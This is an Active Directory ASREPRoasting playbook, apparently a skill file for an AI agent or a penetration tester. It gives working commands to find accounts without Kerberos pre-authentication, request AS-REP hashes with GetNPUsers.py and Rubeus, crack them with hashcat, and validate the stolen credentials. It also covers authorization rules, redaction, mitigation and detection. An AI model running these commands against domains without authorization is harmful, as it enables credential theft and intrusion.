---
name: ad-asreproasting
description: >
  Active Directory ASREPRoasting workflow: discover accounts with Kerberos
  pre-authentication disabled, request AS-REP material safely, crack offline,
  validate impact, protect hash/plaintext artifacts, and report remediation.
  Triggers: ASREPRoast, AS-REP roast, ASREPRoasting, DONT_REQ_PREAUTH,
  preauth not required, GetNPUsers.py, Rubeus asreproast, hashcat 18200,
  Kerberos preauthentication, userAccountControl 4194304.
version: 1.0.0
action_class: active_attack
gate_required: soft
maturity_level: practical_v1
review_status: peer_reviewed
---
# Active Directory ASREPRoasting

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

## Philosophy
ASREPRoasting is an **offline password audit for accounts that do not require Kerberos pre-authentication**. If `DONT_REQ_PREAUTH` is set, the KDC can return AS-REP data encrypted with key material derived from the user's password before the requester proves knowledge of that password. That material can then be cracked offline.

Operator rules:
1. **Scope first** — only test approved domains, DCs, OUs, accounts, and windows.
2. **Enumerate before requesting** — find the misconfiguration with LDAP before producing KDC roast events.
3. **Request once, crack offline** — do not turn ASREPRoasting into spraying or repeated online attempts.
4. **Protect credentials** — AS-REP hashes and cracked plaintexts are sensitive material.
5. **Validate minimally** — one benign auth check proves impact unless RoE authorizes more.

This skill assumes an authorized internal assessment. Pair with `ad-methodology-enum` for domain context and `ad-bloodhound-attack-paths` for privilege prioritization.

---
## Phase 0 — Scope, Inputs, and Workspace
Confirm before touching LDAP or the KDC:
- Domain(s), DCs, source host, test account, and time window are in scope.
- The RoE separately authorizes enumeration, AS-REP requests, offline cracking, and credential validation.
- No-password username testing is explicitly approved if you plan to use it.
- Directory writes to set or clear `DONT_REQ_PREAUTH` are separately approved; they are not normal ASREPRoasting.
- Storage, retention, redaction, and escalation rules for cracked credentials are known.

```bash
mkdir -p ad-asreproast/{ldap,users,hashes,cracked,evidence}
chmod 700 ad-asreproast
script -q -a ad-asreproast/evidence/terminal.log
export DOMAIN='corp.example.local'
export REALM='CORP.EXAMPLE.LOCAL'
export DC_IP='10.0.0.10'
export DC_FQDN='dc01.corp.example.local'
export USER='analyst'
```

Kerberos is time-sensitive:
```bash
sudo ntpdate "$DC_FQDN" || sudo chronyd -q "server $DC_FQDN iburst"
kinit "$USER@$REALM"
klist
```

---
## Phase 1 — Know the Target Condition
`DONT_REQ_PREAUTH` is a `userAccountControl` bit:

| Item | Value | Meaning |
|---|---:|---|
| `DONT_REQ_PREAUTH` | `4194304` / `0x400000` | Kerberos pre-authentication is not required. |
| LDAP bitwise OID | `1.2.840.113556.1.4.803` | Match accounts where a bit is set. |
| Disabled bit | `2` / `0x2` | Exclude disabled accounts from normal impact counts. |
| Hashcat mode | `18200` | Kerberos 5 AS-REP etype 23 (`$krb5asrep$23$...`). |

Enabled-user LDAP filter:
```text
(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))
```

Username enumeration by Kerberos errors (`PREAUTH_REQUIRED` vs `C_PRINCIPAL_UNKNOWN`) can reveal valid users, but it still generates KDC traffic for each candidate. Use only approved, throttled lists.

---
## Phase 2 — Enumerate Preauth-Not-Required Accounts
Goal: build a target list and impact context before AS-REP collection.

### Linux
```bash
# LDAP filter via ldapsearch; keep attributes focused.
ldapsearch -LLL -H "ldap://$DC_FQDN" -D "$DOMAIN\\$USER" -W \
  -b "DC=corp,DC=example,DC=local" \
  '(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' \
  sAMAccountName userPrincipalName distinguishedName pwdLastSet memberOf adminCount userAccountControl \
  | tee ad-asreproast/ldap/preauth_not_required.ldif

# bloodyAD equivalent.
bloodyAD -u "$USER" -p '<PASS>' -d "$DOMAIN" --host "$DC_IP" get search \
  --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' \
  --attr sAMAccountName,userPrincipalName,pwdLastSet,memberOf,adminCount \
  | tee ad-asreproast/ldap/bloodyad_preauth.txt
```

### Windows
```powershell
New-Item -ItemType Directory -Force .\ad-asreproast\ldap,.\ad-asreproast\hashes,.\ad-asreproast\evidence | Out-Null

Get-ADUser -LDAPFilter '(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' `
  -Properties userPrincipalName,pwdLastSet,memberOf,adminCount,userAccountControl,Enabled |
  Select SamAccountName,UserPrincipalName,Enabled,PwdLastSet,AdminCount,UserAccountControl,DistinguishedName |
  Export-Csv .\ad-asreproast\ldap\preauth_not_required.csv -NoTypeInformation

Get-DomainUser -PreauthNotRequired -Properties samaccountname,userprincipalname,pwdlastset,memberof,admincount,useraccountcontrol |
  Select samaccountname,userprincipalname,pwdlastset,admincount,useraccountcontrol,memberof |
  Export-Csv .\ad-asreproast\ldap\powerview_preauth.csv -NoTypeInformation
```

Prioritize enabled accounts with old `pwdLastSet`, human/service naming patterns, `adminCount=1`, privileged group membership, VPN/jump-box access, or BloodHound paths. De-prioritize disabled users, out-of-scope OUs, test accounts, and likely honey accounts.

---
## Phase 3 — Request AS-REP Hashes Surgically
Every successful roast request can log Event ID 4768 with pre-authentication type `0`. Request selected accounts unless broad collection is explicitly approved.

### Linux — Impacket GetNPUsers
```bash
# Single known target — preferred.
GetNPUsers.py "$DOMAIN/" -no-pass -usersfile <(printf '%s\n' 'svc_legacy') \
  -dc-ip "$DC_IP" -format hashcat \
  -outputfile ad-asreproast/hashes/svc_legacy.asrep

# Approved list; review target_sam.txt first, one sAMAccountName per line.
GetNPUsers.py "$DOMAIN/$USER:<PASS>" -usersfile ad-asreproast/users/target_sam.txt \
  -dc-ip "$DC_IP" -format hashcat \
  -outputfile ad-asreproast/hashes/selected.asrep

# Existing Kerberos ccache.
GetNPUsers.py -k -no-pass "$DOMAIN/" -usersfile ad-asreproast/users/target_sam.txt \
  -dc-ip "$DC_IP" -format hashcat \
  -outputfile ad-asreproast/hashes/selected_kerb.asrep

# Broad authenticated request only when RoE says yes.
GetNPUsers.py "$DOMAIN/$USER:<PASS>" -request -dc-ip "$DC_IP" \
  -format hashcat -outputfile ad-asreproast/hashes/all_authorized.asrep
```

No-password username testing is KDC probing plus roasting; use only approved, throttled lists (`GetNPUsers.py "$DOMAIN/" -no-pass -usersfile approved_usernames.txt ...`).

### Windows — Rubeus / ASREPRoast.ps1
```powershell
.\Rubeus.exe asreproast /user:svc_legacy /format:hashcat /nowrap /outfile:ad-asreproast\hashes\svc_legacy.asrep

.\Rubeus.exe asreproast /ldapfilter:'(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' /format:hashcat /nowrap /outfile:ad-asreproast\hashes\selected.asrep
```

One valid `$krb5asrep$23$...` line per account is enough. Do not repeatedly roast the same account across tools unless you need cross-tool validation.

---
## Phase 4 — Hash Hygiene and Offline Cracking
Treat hashes as credentials. Do not paste full hashes into chat, tickets, or screenshots.

```bash
chmod 600 ad-asreproast/hashes/* 2>/dev/null
cat ad-asreproast/hashes/*.asrep 2>/dev/null \
  | grep '^\$krb5asrep\$23\$' | sort -u \
  > ad-asreproast/hashes/asrep_etype23.hashes
wc -l ad-asreproast/hashes/asrep_etype23.hashes | tee ad-asreproast/evidence/hash_count.txt
sha256sum ad-asreproast/hashes/*.asrep ad-asreproast/hashes/asrep_etype23.hashes 2>/dev/null \
  > ad-asreproast/evidence/hash_file_sha256.txt
```

Crack offline within the agreed time/budget:
```bash
hashcat -m 18200 -a 0 ad-asreproast/hashes/asrep_etype23.hashes wordlist.txt \
  -r rules/best64.rule --session asrep_18200
hashcat -m 18200 --show ad-asreproast/hashes/asrep_etype23.hashes \
  > ad-asreproast/cracked/asrep_etype23.cracked
chmod 600 ad-asreproast/cracked/*
```

If nothing cracks, report the exposure honestly. The account remains exposed to future offline cracking, but impact depends on password strength and privilege.

---
## Phase 5 — Validate Impact Without Lockouts
A cracked password is a finding. Validate current usability with one benign check and then stop.

```bash
netexec smb "$DC_FQDN" -u svc_legacy -p '<CRACKED_PASS>' --shares \
  | tee ad-asreproast/evidence/svc_legacy_validation.txt

kinit 'svc_legacy@CORP.EXAMPLE.LOCAL'
klist | tee ad-asreproast/evidence/svc_legacy_klist.txt
```

```powershell
runas /netonly /user:CORP\svc_legacy cmd.exe
whoami /user
```

Validation discipline:
- Check lockout policy before online password use.
- Do not retry uncertain plaintexts or spray recovered passwords.
- Do not read mail, files, or secrets unless separately authorized.
- If validation fails, record timestamp and error; the password may have rotated.

---
## Phase 6 — Account and Hash Handling
Protect collected material:
```bash
awk -F: '{print $1":<redacted>"}' ad-asreproast/cracked/asrep_etype23.cracked \
  > ad-asreproast/evidence/cracked_redacted.txt
sha256sum ad-asreproast/cracked/asrep_etype23.cracked \
  > ad-asreproast/evidence/cracked_file_sha256.txt
```

Handling rules:
- Store raw hashes and plaintexts only in approved encrypted storage or vaults.
- Redact plaintexts in findings; include account name, privilege context, hash type, and proof.
- Follow retention/destruction dates in the RoE.
- Escalate immediately if a high-privilege password cracks.

---
## Phase 7 — Do Not Create the Vulnerability Unless Explicitly Authorized
Setting `DONT_REQ_PREAUTH` is account manipulation, not standard ASREPRoasting. It creates a new weakness, generates directory-change telemetry, and can affect production authentication.

Only proceed with explicit directory-write authorization for the exact object, before/after `userAccountControl` evidence, one AS-REP request, and confirmed cleanup. Prefer reporting existing no-preauth accounts; if cleanup cannot be confirmed, stop and escalate.

---
## Phase 8 — Evidence, Reporting, and Mitigation
Collect:
- Scope note, especially for no-password testing or directory writes.
- LDAP output: account, UPN, DN/OU, enabled state, `pwdLastSet`, `adminCount`, groups.
- AS-REP request commands, timestamps, source host, DC, and unique hash count.
- Hash prefix (`$krb5asrep$23$`) and SHA256 of hash files; redact raw hashes by default.
- Cracking command, wordlist/rules summary, duration, and cracked/not-cracked status.
- One benign validation artifact per recovered credential.

Example finding wording:
```text
CORP\svc_legacy had Kerberos pre-authentication disabled (`DONT_REQ_PREAUTH`).
One authorized AS-REP request returned a `$krb5asrep$23$...` hash. Offline cracking recovered the account password, and one SMB authentication check confirmed validity. No lateral movement or password spraying was performed.
```

Mitigation:
- Clear `Do not require Kerberos preauthentication` for normal users and services.
- Rotate passwords for exposed accounts; use long random secrets or gMSA/dMSA for services.
- Document and time-bound any legacy exceptions.
- Monitor Event ID 4768 preauth type `0` and `userAccountControl` changes.
- Remediate privileged and old-password accounts first.

---
## MITRE ATT&CK Mapping
- **T1558.004 — Steal or Forge Kerberos Tickets: AS-REP Roasting**: request AS-REP material for users without Kerberos pre-authentication and crack offline.
- **T1087.002 — Account Discovery: Domain Account**: enumerate accounts and UAC flags through LDAP/AD tooling.
- **T1110.002 — Brute Force: Password Cracking**: offline cracking of captured AS-REP hashes.
- **T1069.002 — Permission Groups Discovery: Domain Groups**: prioritize roastable accounts by privilege context.
- **T1098 — Account Manipulation**: changing `userAccountControl` when explicitly authorized.
- **T1552.001 — Unsecured Credentials: Credentials In Files**: hashes and cracked passwords require protected storage.

---
## Pitfalls
- Confusing ASREPRoasting with Kerberoasting; this is AS-REP/no-preauth, not SPN/TGS roasting.
- Running large no-password username lists at high volume against the KDC.
- Mishandling raw hashes or plaintexts because cracking is “offline.”
- Causing lockouts by validating cracked passwords repeatedly.
- Forgetting time sync and misreading Kerberos clock-skew errors.
- Reporting only the cracked password while omitting `DONT_REQ_PREAUTH` as the root cause.
- Changing `userAccountControl` without explicit write authorization and cleanup proof.
- Counting disabled or out-of-scope accounts in impact totals.
- Assuming an uncracked AS-REP hash is no finding.

---
## OPSEC Notes
- ASREPRoasting creates KDC telemetry, commonly Security Event ID 4768 with pre-authentication type `0`; Rubeus often produces etype `0x17`.
- Authenticated LDAP discovery is usually lower-noise than blind username probing.
- Throttling and target selection reduce spikes but do not make activity invisible.
- No local admin or LSASS access is required; avoid invasive credential-theft paths for this technique.
- Use a dedicated low-privilege test account where possible for clean attribution.
- Keep raw hashes, cracked files, and validation logs out of shared chat and ticket systems.

---
## Detection Note (Blue Team)
Hunt AS-REP requests that do not include pre-authentication:
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4768} -MaxEvents 5000 |
  Where-Object {
    ($_.Message -match 'Pre-Authentication Type:\s+0') -and
    ($_.Message -match 'Ticket Encryption Type:\s+(0x17|0x11|0x12)')
  } |
  Select TimeCreated,ProviderName,Id,Message
```

Alert on: many 4768 requests from one client, preauth type `0` for privileged or stale-password accounts, new `DONT_REQ_PREAUTH` directory changes, and no-preauth requests followed by successful logons from unusual hosts. Harden by clearing the flag, rotating exposed passwords, moving services to gMSA/dMSA or long random secrets, and documenting legacy exceptions.
